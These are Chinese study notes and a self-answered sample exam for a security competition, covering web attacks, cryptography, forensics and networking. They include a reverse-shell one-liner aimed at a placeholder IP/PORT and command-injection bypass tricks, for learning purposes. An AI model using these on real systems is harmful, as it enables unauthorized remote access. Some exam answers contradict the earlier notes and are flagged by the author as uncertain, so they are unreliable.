以下是整理后的 Markdown 结构文档，按原内容分类并**折叠答案**（使用 `<details>` 标签），同时**补充了新知识点**（标注为 🆕）。可直接用于背诵或笔记。

---

# Web 安全 知识清单（折叠答案版）

> 说明：点击每条题目下方的“展开答案”查看内容。带 🆕 的为新增知识点。

---

## 一、Web 安全基础

<details>
<summary>命令执行函数有哪些？</summary>

`system()`、`passthru()`、`shell_exec()`、`exec()`、反引号 `` ` ``

</details>

<details>
<summary>SQL 注入的有效防御方式？</summary>

参数化查询（PreparedStatement）、ORM 框架、数据库权限最小化。关键字过滤不可靠；输出 HTML 实体编码是 XSS 防御，不是 SQL 注入防御。

</details>

<details>
<summary>XSS 分为哪几类？</summary>

- 存储型（存入数据库）
- 反射型（诱导点击恶意 URL）
- DOM 型（纯客户端，不与服务器交互）

</details>

<details>
<summary>XSS 的有效防御方式？</summary>

HTML 转义多种特殊字符、CSP（内容安全策略）、HttpOnly Cookie。仅转义 "双箭头" 不够。

</details>

<details>
<summary>文件上传的有效防御方式？</summary>

扩展名白名单、存储在 Web 根目录外、重命名文件、第三方扫描。仅验证 Content-Type 不可靠（可篡改）。

</details>

<details>
<summary>PHP 中绝对等于的运算符？</summary>

`===`

</details>

<details>
<summary>读取外部 XML 时应如何防护？</summary>

关闭 DTD 解析（防 XXE）。

</details>

<details>
<summary>前端如何避免注入？</summary>

避免 `eval()`，改用 `JSON.parse()`。

</details>

<details>
<summary>🆕 CSRF 与 XSS 的区别？</summary>

CSRF（跨站请求伪造）利用用户已登录的会话发起非预期请求，不依赖窃取 Cookie；防御用 CSRF Token、SameSite Cookie、校验 Referer。XSS 是注入恶意脚本，防御用转义、CSP、HttpOnly。

</details>

<details>
<summary>🆕 SSRF 是什么？常见防御？</summary>

服务端请求伪造：攻击者让服务器访问内网/本地资源。防御：限制协议与目标地址白名单、禁用危险协议（file、gopher、dict）、校验内网 IP、限制重定向。

</details>

<details>
<summary>🆕 常见命令执行绕过思路？</summary>

空格绕过（`$IFS`、`${IFS}`、`左箭头`、`%09`）、关键字拼接（`a=b;c=a$b`）、编码绕过（base64）、通配符（`/bin/c?t`）、无回显时用 DNSlog/延时外带。

</details>

<details>
<summary>🆕 SQL 注入常见类型？</summary>

联合查询、报错注入、布尔盲注、时间盲注、堆叠注入、二次注入、宽字节注入。防御核心仍是参数化查询。

</details>

<details>
<summary>🆕 文件包含漏洞（LFI/RFI）防御？</summary>

白名单限制可包含文件、禁止远程包含（`allow_url_include=Off`）、过滤 `../` 与协议伪封装、限制包含目录。

</details>

<details>
<summary>🆕 反序列化漏洞是什么？</summary>

应用将不可信数据反序列化为对象，触发魔术方法（如 PHP `__destruct`、`__wakeup`）执行危险操作。防御：不反序列化不可信数据、签名校验、使用安全序列化格式（JSON）。

</details>

---

## 二、密码学

<details>
<summary>对称加密算法有哪些？</summary>

AES、DES、3DES

</details>

<details>
<summary>非对称加密算法有哪些？</summary>

RSA、ECC

</details>

<details>
<summary>非对称加密的适用场景？</summary>

SSL/TLS 证书验证、数字签名、密钥交换、比特币签名。不适合大型文件加密（速度慢）。

</details>

<details>
<summary>MD5 的特点？</summary>

输出 128 位，存在碰撞攻击，不适合安全场景。

</details>

<details>
<summary>SHA-256 的特点？</summary>

输出 256 位，可用于完整性校验。

</details>

<details>
<summary>哈希函数的特性？</summary>

单向不可逆、加盐防御彩虹表、HMAC 需密钥。

</details>

<details>
<summary>Base64 的编码特征？</summary>

大小写字母 + 数字 + `+` `/`，尾部可能有 `=` 或 `==`。

</details>

<details>
<summary>URL 编码的特征？</summary>

含 `%`

</details>

<details>
<summary>摩斯密码的特征？</summary>

点划（`.` `-`）

</details>

<details>
<summary>云影密码的特征？</summary>

密文由 `01248` 数字构成。

</details>

<details>
<summary>JSFuck 的特征？</summary>

由 `[]()!+` 构成。

</details>

<details>
<summary>aaencode 的特征？</summary>

含颜文字表情符号。

</details>

<details>
<summary>RSA 常见攻击方式？</summary>

模数分解（p、q 不当）、低加密指数攻击（e 很小）、共模攻击（同一明文不同公钥）、费马分解（p、q 相近）。

</details>

<details>
<summary>🆕 AES 的分组长度与密钥长度？</summary>

分组长度固定 128 位；密钥长度可为 128/192/256 位（AES-128/192/256）。工作模式常见 ECB（不安全）、CBC、CTR、GCM。

</details>

<details>
<summary>🆕 ECB 模式为什么危险？</summary>

相同明文块产生相同密文块，可泄露数据模式（如 ECB 企鹅图）。应使用 CBC/GCM 等模式并加随机 IV。

</details>

<details>
<summary>🆕 哈希长度扩展攻击是什么？</summary>

对 `H(secret || message)` 类构造，攻击者无需知道 secret 即可在已知哈希后追加数据。防御：用 HMAC 而非简单拼接。

</details>

<details>
<summary>🆕 数字签名与加密的区别？</summary>

加密用接收方公钥（保密）；签名用发送方私钥（认证与完整性）。签名后可用发送方公钥验证。

</details>

---

## 三、杂项与隐写

<details>
<summary>PNG 文件头与文件尾？</summary>

文件头：`89504E47`；文件尾：`AE426082`

</details>

<details>
<summary>JPG 文件头与文件尾？</summary>

文件头：`FFD8FF`；文件尾：`FFD9`

</details>

<details>
<summary>exiftool 的用途？</summary>

查看/提取文件元数据。

</details>

<details>
<summary>stegsolve 的用途？</summary>

LSB 隐写分析、通道查看。

</details>

<details>
<summary>binwalk 的用途？</summary>

分离隐藏文件、固件分析。

</details>

<details>
<summary>strings 的用途？</summary>

搜索可打印字符串。

</details>

<details>
<summary>Wireshark 的用途？</summary>

流量包分析。

</details>

<details>
<summary>foremost 的用途？</summary>

文件分离/提取。

</details>

<details>
<summary>零宽字节隐写常用字符？</summary>

`U+200B`、`U+200C` 可隐藏信息。

</details>

<details>
<summary>🆕 GIF 文件头？</summary>

`47494638`（GIF8）

</details>

<details>
<summary>🆕 ZIP 文件头？</summary>

`504B0304`

</details>

<details>
<summary>🆕 图片隐写常见方向？</summary>

LSB 低位隐写、文件尾追加数据、EXIF 注释、多图拼接（binwalk/foremost 分离）、盲水印、JPG 冗余字段。

</details>

---

## 四、二进制与逆向

<details>
<summary>PE 文件结构包含哪些？</summary>

DOS 头、节表、导入表、导出表。ELF 头不属于 PE。

</details>

<details>
<summary>栈溢出的核心原理？</summary>

覆盖返回地址控制执行流。

</details>

<details>
<summary>格式化字符串写值用哪个格式符？</summary>

`%n`

</details>

<details>
<summary>UPX 是什么？</summary>

常见壳，需脱壳后分析。

</details>

<details>
<summary>IDA Pro 的用途？</summary>

静态反汇编。

</details>

<details>
<summary>OllyDbg / x64dbg 的用途？</summary>

动态调试。

</details>

<details>
<summary>🆕 ELF 文件头魔数？</summary>

`7F 45 4C 46`（`\x7fELF`）

</details>

<details>
<summary>🆕 常见保护机制缩写？</summary>

Canary（栈保护）、NX/DEP（不可执行）、PIE/ASLR（地址随机化）、RELRO（GOT 保护）。

</details>

---

## 五、网络与系统

<details>
<summary>只允许 192.168.1.80/32 访问，可用哪些手段？</summary>

本机防火墙、网络防火墙、`hosts.allow` / `hosts.deny`

</details>

<details>
<summary>DDOS 反射攻击中反射倍数最大的是？</summary>

MEMCACHE

</details>

<details>
<summary>Python 启动 HTTP 服务的命令？</summary>

`python3 -m http.server 9000`

</details>

<details>
<summary>反弹 shell 的典型命令？</summary>

`/bin/bash -i >& /dev/tcp/IP/PORT 0>&1`

</details>

<details>
<summary>查找 SUID 文件的命令？</summary>

`find / -perm -4000`

</details>

<details>
<summary>🆕 Linux 查看开放端口的命令？</summary>

`ss -tulnp` 或 `netstat -tulnp`

</details>

<details>
<summary>🆕 常见 Web 端口？</summary>

HTTP 80、HTTPS 443、Tomcat 8080、MySQL 3306、Redis 6379、SSH 22、RDP 3389。

</details>

---

## 六、应急响应与安全评估

<details>
<summary>应急响应的目标？</summary>

最小化事件的影响。

</details>

<details>
<summary>哪些属于静态数据提取类型？</summary>

系统日志、系统进程、文件元数据属于静态数据；网络数据包不属于（属于动态数据）。

</details>

<details>
<summary>安全评估的方法包括哪些？</summary>

风险评估、威胁建模、渗透测试；“减少扫描”不属于安全评估方法。

</details>

<details>
<summary>不属于入侵检测系统的是？</summary>

IETF（互联网工程任务组，是标准组织）。

</details>

<details>
<summary>TCP 序号猜测可实施什么攻击？</summary>

TCP 会话劫持攻击。

</details>

<details>
<summary>不属于数据库基本安全机制的是？</summary>

电磁屏蔽（属于物理层面防护）。

</details>

<details>
<summary>基于特征的 IDS 做出反应需要什么？</summary>

特征库。

</details>

<details>
<summary>不属于入侵检测收集的信息是？</summary>

目录和文件的内容（通常收集日志、非期望行为、物理入侵信息）。

</details>

<details>
<summary>安全评估的目的？</summary>

漏洞分析。

</details>

<details>
<summary>🆕 应急响应标准流程（PDCERF）？</summary>

准备（Preparation）→ 检测（Detection）→ 抑制（Containment）→ 根除（Eradication）→ 恢复（Recovery）→ 总结/事后分析（Follow-up）。

</details>

<details>
<summary>🆕 常见日志位置（Linux）？</summary>

`/var/log/secure`（认证）、`/var/log/messages`（系统）、`/var/log/auth.log`（Debian 系认证）、Web 访问日志如 `/var/log/nginx/access.log`。

</details>

---

## 七、网络协议与设备

<details>
<summary>POP3 端口？</summary>

TCP 110

</details>

<details>
<summary>目标计算机与网关通信失败且导致重定向的攻击？</summary>

ARP 欺骗。

</details>

<details>
<summary>“UDP 提供可靠传输”这个描述正确吗？</summary>

错误，UDP 不可靠。

</details>

<details>
<summary>ASPX 网站的配置文件？</summary>

`web.config`

</details>

<details>
<summary>防止 MAC 地址泛洪攻击的方法？</summary>

端口安全（Port Security）。

</details>

<details>
<summary>🆕 常见协议默认端口？</summary>

FTP 21、SSH 22、Telnet 23、SMTP 25、DNS 53、HTTP 80、POP3 110、IMAP 143、HTTPS 443、MySQL 3306、RDP 3389。

</details>

---

## 八、编程与密码学基础

<details>
<summary>Python 实例调用方法的语法？</summary>

`f.add_food()`

</details>

<details>
<summary>Python 私有方法的命名？</summary>

`__add_one`（双下划线开头）。

</details>

<details>
<summary>MD5 主循环轮数？</summary>

4 轮

</details>

<details>
<summary>🆕 Python 中 `==` 与 `is` 的区别？</summary>

`==` 比较值相等；`is` 比较对象身份（内存地址）。小整数/字符串驻留可能导致 `is` 偶然为真，不应依赖。

</details>

---

## 九、信息安全管理体系（ISO/IEC 27001）

<details>
<summary>CIA 三要素？</summary>

保密性、完整性、可用性。

</details>

<details>
<summary>ISO/IEC 27001 的性质？</summary>

信息安全管理体系要求标准，可用于第三方认证。

</details>

<details>
<summary>风险值由什么决定？</summary>

不仅由资产重要程度决定（还涉及威胁、脆弱性）。

</details>

<details>
<summary>等级保护 2.0 第三级测评周期？</summary>

每年至少一次（“每两年”为错误）。

</details>

<details>
<summary>残余风险的定义？</summary>

采取安全措施后剩余的风险，而非完全消除。

</details>

<details>
<summary>BIA（业务影响分析）的作用？</summary>

业务连续性管理的基础，用于识别业务关键程度及最大可接受中断时间。

</details>

<details>
<summary>ISO/IEC 27005 是什么？</summary>

信息安全风险评估的具体指南。

</details>

---

## 十、风险处理与安全原则

<details>
<summary>风险处理策略有哪些？</summary>

风险规避、风险转移、风险减轻、风险接受。“风险放大”不属于标准策略。

</details>

<details>
<summary>渗透测试的前提？</summary>

必须获得目标系统的明确授权。

</details>

<details>
<summary>SQL 注入的有效防御？</summary>

参数化查询、输入验证。仅靠关键字过滤不够。

</details>

<details>
<summary>🆕 最小权限原则的含义？</summary>

主体只授予完成其任务所必需的最小权限，降低误用与攻击面。

</details>

<details>
<summary>🆕 纵深防御（Defense in Depth）的含义？</summary>

部署多层互补的安全控制，单层失效时仍有其他层防护。

</details>

---

## 十一、高频混淆点速记

<details>
<summary>MD5 输出长度？</summary>

128 位（不是 256）。

</details>

<details>
<summary>AES 属于哪类加密？</summary>

对称加密。

</details>

<details>
<summary>RSA/ECC 属于哪类加密？</summary>

非对称加密。

</details>

<details>
<summary>SHA-256 属于什么算法？</summary>

哈希算法（不是加密算法）。

</details>

<details>
<summary>数据库审计形式中不属于 Oracle 提供的是？</summary>

备份审计。

</details>

<details>
<summary>应急响应流程的最后阶段？</summary>

事后分析。

</details>

<details>
<summary>PKI 服务器身份认证证书是？</summary>

服务器证书。

</details>

<details>
<summary>🆕 HTTPS 默认端口与所用协议？</summary>

443，基于 TLS（前身 SSL）。

</details>

<details>
<summary>🆕 对称与非对称加密的组合使用（混合加密）？</summary>

用非对称加密交换/加密对称密钥，再用对称加密（如 AES）加密大量数据，兼顾安全与效率（TLS 即如此）。

</details>

---

> **背诵建议**：优先掌握第一、二、四部分（Web 安全基础、密码学、应急响应与安全评估），这些在近年赛项理论题中出现频率最高。🆕 标记项为补充扩展，可按需记忆。

---

# 赛项理论选择题（职业素养 100 分）

> **来源**：[2025 学年湖北省「信息安全管理与评估」赛项样题卷（五）](https://www.cnblogs.com/yfceshi/p/19047277) 的「职业素养」部分。
> **结构**：单选 **35 题 × 2 分 = 70 分** + 多选 **10 题 × 3 分 = 30 分** = **100 分**。
> **重要说明**：原页面**只给题目、不给答案**。下面的答案与解析是我逐题推导的，**标 ⚠️ 的把握不足**，请以你的教材/老师讲义为准。
> **用法**：先自己选，再点开对答案。错题把解析抄进错题本。

---

## 一、单选题（35 题，每题 2 分）

<details>
<summary>1. 《中华人民共和国个人信息保护法》自（ ）起施行</summary>

A. 2020 年 11 月 1 日
B. 2021 年 11 月 1 日
C. 2022 年 1 月 1 日
D. 2021 年 1 月 1 日


**答案：B. 2021 年 11 月 1 日**

解析：2021-08-20 十三届全国人大常委会通过，2021-11-01 施行。

</details>

<details>
<summary>2. 部署大中型 IPSEC VPN 时，从安全性和维护成本考虑，建议采取什么技术手段做设备间的身份验证？</summary>

A. 预共享密钥
B. 数字证书
C. 路由协议验证
D. 802.1x


**答案：B. 数字证书**

解析：预共享密钥（PSK）在大规模组网时**分发和管理成本高**、且一旦一台设备泄露全部受影响；数字证书（PKI）可集中签发/吊销，扩展性好。**记忆点：小规模用 PSK，大中型用证书。**

</details>

<details>
<summary>3. 通过设置网络接口（网卡）的（ ），能够使其接受目的地址并不指向自己的网络数据包，从而达到网络嗅探攻击的目的？</summary>

A. 共享模式
B. 交换模式
C. 混杂模式
D. 随机模式


**答案：C. 混杂模式（Promiscuous Mode）**

解析：网卡默认只接收目的 MAC 是自己的帧（单播）+ 广播/组播；设为混杂模式后**接收所有经过的帧**。这是 ARP 欺骗 + 嗅探的组合前提。

</details>

<details>
<summary>4. 下面哪一项不是 hash 函数的等价提法？</summary>

A. 压缩信息函数
B. 哈希函数
C. 单向散列函数
D. 杂凑函数


**答案：A. 压缩信息函数**

解析：hash 函数的等价叫法 = 哈希函数 / 散列函数 / **单向散列函数** / **杂凑函数**。没有"压缩信息函数"这个说法。

</details>

<details>
<summary>5. 关于检查点（Checkpoint）的说法，错误的是？</summary>

A. 检查点记录的内容包括建立检查点时正在执行的事务清单和这些事务最近一个日志记录的地址
B. 在检查点建立的同时，数据库管理系统会将当前缓冲区中的所有信息记录写入数据库中
C. 数据库管理员应定时手动建立检查点，保证数据库系统出现故障时可以快捷恢复数据库数据
D. 应用检查点进行恢复时需要从“重新开始文件”中找到最近一个检查点在日志记录中的地址


**答案：C. 数据库管理员应定时手动建立检查点**

解析：检查点是 **DBMS 按设定周期/条件自动建立**的（如每 N 分钟、日志满 N 个块），不需要 DBA 手动敲。A/D 描述的是检查点记录内容和恢复时查"重新开始文件"，B 描述的是建立检查点时把日志和脏页刷盘——都符合教材。

⚠️ 把握中等：B 的表述"所有信息记录写入数据库"略含糊（教材说刷日志 + 刷脏页），但 C 的错误更明确。

</details>

<details>
<summary>6. VPN 网络需要运行动态路由协议并提供私网数据加密，通常采用什么技术手段实现？</summary>

A. GRE
B. GRE+IPSEC
C. L2TP
D. L2TP+IPSEC


**答案：B. GRE + IPSEC**

解析：**GRE 负责封装组播/广播和路由协议报文**（IPSec 只能传单播，跑不了 OSPF 这类组播路由协议），**IPSec 负责加密**。所以"动态路由 + 加密"= GRE over IPSec。
- GRE 单独用：能跑路由，但不加密
- IPSec 单独用：加密，但跑不了动态路由
- L2TP/L2TP+IPSec：拨号接入场景，不是站点间跑路由

</details>

<details>
<summary>7. 关于 TCP 协议的描述中，错误的是？</summary>

A. 提供全双工服务
B. 采用重发机制实现流量控制
C. 采用三次握手确保连接建立
D. 采用自适应方法确定重发前等待时间


**答案：B. 采用重发机制实现流量控制**

解析：TCP **流量控制靠滑动窗口**（接收方通告窗口大小）；**重发（超时重传/快重传）是差错控制/可靠传输**，不是流量控制。A 全双工、C 三次握手、D RTT 自适应重发时间都对。

</details>

<details>
<summary>8. 部署 IPSEC VPN 网络时，每条加密 ACL 将消耗多少 IPSEC SA 资源？</summary>

A. 1 个
B. 2 个
C. 3 个
D. 4 个


**答案：B. 2 个**

解析：一条加密 ACL 对应一条隧道，而 IPSec 是**单向**的，所以每个方向各一个 SA（入 + 出），共 **2 个 SA**。这是"ACL 数量 × 2 = SA 数量"的规划口诀。

</details>

<details>
<summary>9. m-序列本身是适宜的伪随机序列产生器，但只有在（ ）下，破译者才不能破解这个伪随机序列</summary>

A. 唯密文攻击
B. 已知明文攻击
C. 选择明文攻击
D. 选择密文攻击


**答案：A. 唯密文攻击**

解析：m-序列由线性反馈移位寄存器（LFSR）产生，只要知道**连续 2n 位输出**（n 为寄存器级数），用 Berlekamp-Massey 算法就能反推出反馈多项式 → 即**已知明文/选择明文下必破**。所以只有在攻击者拿不到对应明文（唯密文）时才安全。

⚠️ 把握中等，记住"LFSR 怕已知明文"这一条即可。

</details>

<details>
<summary>10. 在强制存取控制机制中，当主体的许可证级别等于客体的密级时，主体可以对客体进行如下操作（ ）</summary>

A. 读取
B. 写入
C. 不可操作
D. 读取、写入


**答案：D. 读取、写入**

解析：Bell-LaPadula 模型两条规则——
- **简单安全特性（不上读）**：主体只能读级别 ≤ 自己的客体 → 相等可以**读**
- **\*-特性（不下写）**：主体只能写级别 ≥ 自己的客体 → 相等可以**写**

所以**相等时读写都可以**。

</details>

<details>
<summary>11. 应急事件响应和恢复措施的目标是（ ）</summary>

A. 保证信息安全
B. 最小化事件的影响
C. 找出事件的责任人
D. 加强组织内部的监管


**答案：B. 最小化事件的影响**

解析：应急响应的目标不是"找出责任人"（那是调查/追责），也不是"保证信息安全"（太宽泛），而是 **把事件造成的损失和影响压到最小**，并尽快恢复业务。

</details>

<details>
<summary>12. 外部数据包过滤路由器只能阻止一种类型的 IP 欺骗，即（ ），而不能阻止 DNS 欺骗</summary>

A. 内部主机伪装成外部主机的 IP
B. 内部主机伪装成内部主机的 IP
C. 外部主机伪装成外部主机的 IP
D. 外部主机伪装成内部主机的 IP


**答案：D. 外部主机伪装成内部主机的 IP**

解析：边界路由器在**入方向**丢弃"源地址属于内部网段"的包 → 阻止外部伪造内网源 IP（这是最经典的一类 IP 欺骗）。但它看不出 DNS 层面的伪造。

</details>

<details>
<summary>13. 目标计算机与网关通信失败，更会导致通信重定向的攻击形式是？</summary>

A. 病毒
B. 木马
C. DOS
D. ARP 欺骗


**答案：D. ARP 欺骗**

解析：ARP 欺骗的本质是**告诉目标"网关的 MAC 是我"**，目标就把发往网关的流量发给攻击者 → 通信被重定向（中间人）。"与网关通信失败"正是 ARP 缓存被污染后的典型症状。

</details>

<details>
<summary>14. 假设明文为 abc，经恺撒密码加密后，密文为 bcd，则密钥为？</summary>

A. 1
B. 2
C. 3
D. 4


**答案：A. 1**

解析：a→b、b→c、c→d，每个字母**后移 1 位**，密钥 = 1。

</details>

<details>
<summary>15. Burp Suite 是用于攻击（ ）的集成平台</summary>

A. web 应用程序
B. 客户机
C. 服务器
D. 浏览器


**答案：A. Web 应用程序**

解析：Burp 是 Web 渗透测试工具（代理拦截、重放、扫描、爆破），攻击目标是 **Web 应用**。

</details>

<details>
<summary>16. 下列有关数据库系统及相关内容的说法中，错误的是？</summary>

A. 数据库系统由计算机软硬件组成的复杂系统，其体系结构与环境硬件平台密切相关
B. 数据库管理系统提供了查询、插入、删除、更新等通用信息管理，但没有给出各种面向具体应用领域的业务处理
C. 数据库中的数据是按照一定的数据模型组织和存储的、可供多个用户共享的、具有最小冗余度的相关数据集合
D. 数据字典记录数据库系统运行时数据库操作情况的日志信息，通常由数据库管理员管理和维护


**答案：D. 数据字典记录数据库系统运行时数据库操作情况的日志信息**

解析：**数据字典 = 元数据**（表结构、字段、索引、约束、权限等"描述数据的数据"）；**记录运行时操作情况的是日志文件（redo/undo log）**。两者混了。

</details>

<details>
<summary>17. 想知道发送到达目标网络要求经过哪些路由器，应该使用什么命令？</summary>

A. Ping
B. Nslookup
C. Traceroute
D. Ipconfig


**答案：C. Traceroute**

解析：`traceroute`（Windows 为 `tracert`）利用逐步递增 TTL，让沿途每台路由器回 ICMP 超时 → 列出路径。ping 测通断，nslookup 查 DNS，ipconfig 看本机配置。

</details>

<details>
<summary>18. 一个完整的密码体制，不包括以下（ ）要素</summary>

A. 明文空间
B. 密文空间
C. 数字签名
D. 密钥空间


**答案：C. 数字签名**

解析：密码体制五要素 = **明文空间、密文空间、密钥空间、加密算法、解密算法**。数字签名是**应用/安全机制**，不是密码体制的构成要素。

</details>

<details>
<summary>19. 下列不属于应用层安全协议的是？</summary>

A. Secure shell
B. 超文本传输协议
C. 电子交易安全协议 SET
D. SSL 协议


**答案：B. 超文本传输协议（HTTP）**

解析：应用层**安全**协议：SSH（安全远程登录）、SET（安全电子交易）、SSL/TLS（保护 HTTP 等应用，教材多归入应用层安全体系）。**HTTP 本身无任何安全机制**（明文），所以不属于"安全协议"。

⚠️ 把握中等：若你的教材把 SSL 归到传输层，则 D 也可选；但按"HTTP 明文"这个最直白的判断，B 更稳。

</details>

<details>
<summary>20. 如果想在类中创建私有方法，下面哪个命名是正确的？</summary>

A. _add_one
B. add_one
C. __add_one
D. __add_one__


**答案：B. add_one**（PHP 语境）／ **A. _add_one**（Python 语境）

解析：
- **PHP**（本赛项主语言）：私有方法靠 **`private` 关键字**声明，命名上没有任何下划线约定，所以就是 `add_one`。双下划线 `__xxx` 是**魔术方法**专用（`__construct`/`__destruct` 等），不能拿来当普通私有方法名。
- **Python**：`_add_one` 单下划线是"私有约定"，`__add_one` 会触发 name mangling。

⚠️ **把握低**：原页面选项的 Markdown 转义把下划线吃掉了（显示成 `_add_one` / `add_one` / `__add_one` / `__add_one__`）。按赛项是 PHP，**选 B**。

</details>

<details>
<summary>21. 下列关于数据库日志文件的说法，错误的是？</summary>

A. 数据库出现事务故障和系统故障时需运用日志文件进行恢复
B. 使用动态转储机制时，必须采用日志记录才能将数据库恢复到一致状态
C. 在 OLTP 系统中，数据文件的空间使用量比日志档案大得多，使用日志备份允许降低数据库的备份空间
D. 日志文件的格式核心有以记录为单位的日志文件和以数据块为单位的日志文件两种


**答案：C. 在 OLTP 系统中，数据文件的空间使用量比日志档案大得多，使用日志备份允许降低数据库的备份空间**

解析：OLTP 系统**事务频繁、日志增长极快**，日志空间常常和数据文件相当甚至更大；"数据文件比日志大得多"这个前提就不成立。

⚠️ 把握中等。

</details>

<details>
<summary>22. SYN Flood 属于？</summary>

A. 拒绝服务攻击
B. 缓冲区溢出攻击
C. 操作系统漏洞攻击
D. 社会工程学攻击


**答案：A. 拒绝服务攻击（DoS/DDoS）**

解析：SYN Flood 用大量半开连接耗尽服务端的 SYN 队列/连接表 → 正常用户无法建立连接。典型 DoS。

</details>

<details>
<summary>23. Shell 编程条件判断中，说法错误的是？</summary>

A. -b 判断文件是否存在，并且是否为块设备文件
B. -c 判断文件是否存在，并且是否为字符设备文件
C. -d 判断文件是否存在，并且是否为目录文件
D. -e 判断文件是否存在，并且是否为普通文件


**答案：D. -e 判断文件是否存在，并且是否为普通文件**

解析：`-e` 只判断**是否存在**（不论类型）；判断"存在且是普通文件"要用 **`-f`**。
- `-b` 块设备 ✅、`-c` 字符设备 ✅、`-d` 目录 ✅

</details>

<details>
<summary>24. 下列哪一项攻击防火墙不能发现而入侵检测系统能够发现？</summary>

A. 拒绝服务攻击
B. 端口扫描
C. 蠕虫病毒攻击
D. 局域网内非法登录


**答案：D. 局域网内非法登录**

解析：防火墙工作在**边界**，只看进出流量，对**内网内部的横向行为**（如局域网内用别人的账号登录）看不见；IDS 部署在内网可基于行为/日志发现。

</details>

<details>
<summary>25. 下面不是保护数据库安全涉及到的任务是（ ）</summary>

A. 确保数据不能被未经过授权的用户执行存取操作
B. 防止未经过授权的人员删除和修改数据
C. 向数据库系统开发商索要源代码，做代码级检查
D. 监视对数据的访问和更改等使用情况


**答案：C. 向数据库系统开发商索要源代码，做代码级检查**

解析：数据库安全任务 = 访问控制（A）、防篡改删除（B）、审计监视（D）。**索要厂商源码做白盒检查**不是使用方保护数据库的常规任务（且现实中拿不到）。

</details>

<details>
<summary>26. 在学校或单位发现自己的计算机感染了病毒，应首先采取什么措施？</summary>

A. 断开网络
B. 告知领导
C. 杀毒
D. 重启


**答案：A. 断开网络**

解析：**先断网止损**（防止病毒扩散、防止被远程控制/数据外传），再杀毒、再上报。顺序错了会把影响扩大。

</details>

<details>
<summary>27. ARP 欺骗的实质是？</summary>

A. 伪造虚拟的 MAC 与 IP 地址的组合
B. 让其他计算机知道自己的存在
C. 窃取用户在网络中传输的数据
D. 扰乱网络的正常运行


**答案：A. 伪造虚拟的 MAC 与 IP 地址的组合**

解析：ARP 协议无认证，攻击者伪造"IP ↔ MAC"的对应关系发 ARP 应答，污染目标主机的 ARP 缓存 → 流量被劫持/重定向。

</details>

<details>
<summary>28. 下列手段中不能用来进行 DNS 欺骗的是？</summary>

A. 缓存感染
B. DNS 信息劫持
C. DNS 重定向
D. 路由重定向


**答案：D. 路由重定向**

解析：DNS 欺骗手段 = **缓存感染（DNS Cache Poisoning）、DNS 信息劫持、DNS 重定向**（改 hosts/改响应）。**路由重定向**改的是 IP 层路径，不改变 DNS 解析结果，所以不属于 DNS 欺骗。

</details>

<details>
<summary>29. 下列数据类型不属于静态数据提取的数据类型的是（ ）</summary>

A. 系统日志
B. 环境进程
C. 网络数据包
D. 文件元数据


**答案：B. 环境进程**

解析：**静态取证** = 不启动/不运行目标系统，直接分析镜像：系统日志（A）、网络数据包（C）、文件元数据（D）都属于静态数据。
**进程列表属于动态数据**——必须系统运行才能看到，断电后就没有了。

</details>

<details>
<summary>30. aspx 的网站配置文件一般存放在哪个文件里？</summary>

A. conn.asp
B. config.php
C. web.config
D. index.aspx


**答案：C. web.config**

解析：ASP.NET 用 **`web.config`**（XML 格式，可配连接字符串、认证、目录权限）。`conn.asp` 是 ASP 时代的数据库连接文件，`config.php` 是 PHP，`index.aspx` 是默认页。

</details>

<details>
<summary>31. bind9 的日志默认保存在？</summary>

A. /var/log/named.log
B. /var/log/named/named.log
C. /var/named/data/named.run
D. /var/log/data/named.run


**答案：C. /var/named/data/named.run**

解析：BIND9 默认 `logging` 配置里的 `default_debug` 通道把调试级日志写到 `data/named.run`，相对 `directory="/var/named"` → 完整路径 **`/var/named/data/named.run`**（CentOS/RHEL 系；Debian 系为 `/var/cache/bind/data/named.run`）。本赛项环境是 CentOS。

⚠️ 把握中等，记住"默认是 named.run，不是 named.log"。

</details>

<details>
<summary>32. 下列选项不属于网络安全机制的是？</summary>

A. 加密机制
B. 签名机制
C. 解密机制
D. 认证机制


**答案：C. 解密机制**

解析：网络安全机制包括**加密机制、数字签名机制、认证（鉴别）机制、访问控制机制、数据完整性机制、抗重放机制**等。**"解密"是加密的逆运算，不是独立的安全机制**（把密文还原本身不提供安全性）。

</details>

<details>
<summary>33. VIM 模式切换的说法中，正确的是？</summary>

A. 命令模式通过 i 命令进入输入模式
B. 输入模式通过 : 切换到末行模式
C. 命令模式通过 ESC 键进入末行模式
D. 末行模式通过 i 进入输入模式


**答案：A. 命令模式通过 i 命令进入输入模式**

解析：Vim 三模式：**命令模式**（默认）→ `i`/`a`/`o` → **输入模式**；输入模式按 `ESC` 回命令模式；命令模式按 `:` 进**末行模式**。B/C/D 全说错。

</details>

<details>
<summary>34. 以下不属于入侵检测中要收集的信息的是？</summary>

A. 系统和网络日志文件
B. 目录和文件的内容
C. 程序执行中不期望的行为
D. 物理形式的入侵信息


**答案：B. 目录和文件的内容**

解析：IDS 收集的四类信息是：**系统和网络日志文件**、**目录和文件中不期望的改变**、**程序执行中不期望的行为**、**物理形式的入侵信息**。
B 错在"内容"——IDS 关心的是**是否被非授权修改（完整性变化）**，不是把文件内容全抓下来。

⚠️ 把握中等。

</details>

<details>
<summary>35. 过滤所依据的信息来源不包括？</summary>

A. IP 包头
B. TCP 包头
C. UDP 包头
D. IGMP 包头


**答案：D. IGMP 包头**

解析：包过滤防火墙依据 **IP 头**（源/目的 IP、协议号、TOS）、**TCP 头**（端口、标志位）、**UDP 头**（端口）做判断。**IGMP 是组播管理协议**，不作为过滤依据。

</details>

---

## 二、多选题（10 题，每题 3 分）

> **策略提示**：多选没有"单选"的容错——少选通常得部分分或不得分，**错选一般不得分**。所以**不确定的选项宁可不选**。下面标"必选"的是确定项。

<details>
<summary>1. 关于类的说法，下面哪些是错误的？</summary>

A. 私有方法和私有变量只能在类的内部使用
B. 一个类只能创建一个实例
C. 两个不同的类中的方法不能重名
D. 创建类的实例时，传入的变量类型要和类中定义的一致


**答案：B、C、D**

- A ✅ 私有方法和私有变量只能在类内部使用 —— **正确**
- B ❌ 一个类只能创建一个实例 —— **错**，可以 new 无数个
- C ❌ 两个不同类中的方法不能重名 —— **错**，不同类里同名方法完全正常
- D ❌ 传参类型必须和类中定义的一致 —— **错**，PHP 是弱类型，会做类型转换

</details>

<details>
<summary>2. Bash 编程中，常见的循环有？</summary>

A. foreach
B. while
C. for
D. until


**答案：B、C、D（while、for、until）**

- `while` ✅、`for` ✅、`until` ✅ 是 Bash 三种循环
- `foreach` ❌ 是 **PHP** 的语法，Bash 没有

</details>

<details>
<summary>3. 以下 Linux 命令中，跟用户与用户组管理相关的命令有哪些？</summary>

A. usermod
B. mkdir
